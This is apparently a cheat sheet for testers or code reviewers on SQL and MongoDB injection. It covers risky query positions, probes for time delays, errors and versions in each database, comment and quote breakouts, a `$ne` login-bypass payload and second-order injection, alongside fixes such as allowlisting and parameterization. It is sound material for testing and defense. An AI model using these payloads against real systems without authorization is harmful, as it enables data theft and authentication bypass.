# SQLi cheat sheet (per-DB + tricky positions)

## Injection in non-value positions (often missed - attackers love these)
- `ORDER BY <col>`: cannot be parameterized -> must allowlist. Test `ORDER BY (CASE WHEN 1=1 THEN 1 ELSE 2 END)`.
- `LIMIT`/`OFFSET`: cast to int; test with `1; SELECT ...`.
- `LIKE '%<x>%'`: input may break out of the literal; also wildcard DoS.
- `IN (<list>)`: building the list by join is a classic concat sink; parameterize each element.
- Column/table name interpolation: allowlist only. Compare the direction token to `asc`/`desc` exactly.
- `GROUP BY`/`HAVING`/JSON path keys (`data->'$key'`): same rule as identifiers.
- Stacked queries (`; SELECT ...`): usually work on PostgreSQL and MSSQL drivers, are off by default in
  MySQL drivers, and are rejected by Python `sqlite3.execute`. Do not assume; UNION/subselect still apply.

## Per-DB time-delay / error probes
| DB | Time-based | Error-based | Version |
|---|---|---|---|
| MySQL/MariaDB | `SLEEP(5)`, `BENCHMARK(5000000,MD5(1))` | `extractvalue(1,concat(0x7e,@@version))`, `updatexml` | `@@version`, `version()` |
| PostgreSQL | `pg_sleep(5)` | `CAST(version() AS int)` | `version()` |
| MSSQL | `WAITFOR DELAY '0:0:5'` | `CONVERT(int,@@version)` | `@@version` |
| Oracle | `dbms_pipe.receive_message(('a'),5)` | `CTXSYS.DRITHSX.SN(...)` | `banner FROM v$version` |
| SQLite | `randomblob(100000000)` (heavy) | `abs(...)` type errors | `sqlite_version()` |

## Comment styles / breakouts
- `--` (space or newline after in some DBs), `#` (MySQL), `/* */`, `;%00`.
- Quote breakouts: `'`, `"`, backtick (MySQL identifiers). Escape doubling `''`.

## NoSQL (MongoDB) operator injection
- JSON body `{"user":"admin","pass":{"$ne":null}}` -> auth bypass. Express `qs` also turns
  `?pass[$ne]=x` into an object. Sinks: query objects built from `req.body`/`req.query` without type-checking
  (`find(req.body)`); `$regex` from user text (ReDoS and blind extraction); `$where` with a JS string. Filter: fields are cast to string / schema-validated.

## Second-order
Payload stored via endpoint A (e.g. profile name `x'--`), executed by endpoint B that builds SQL from the
stored value. Trace both writes and reads of the same column.
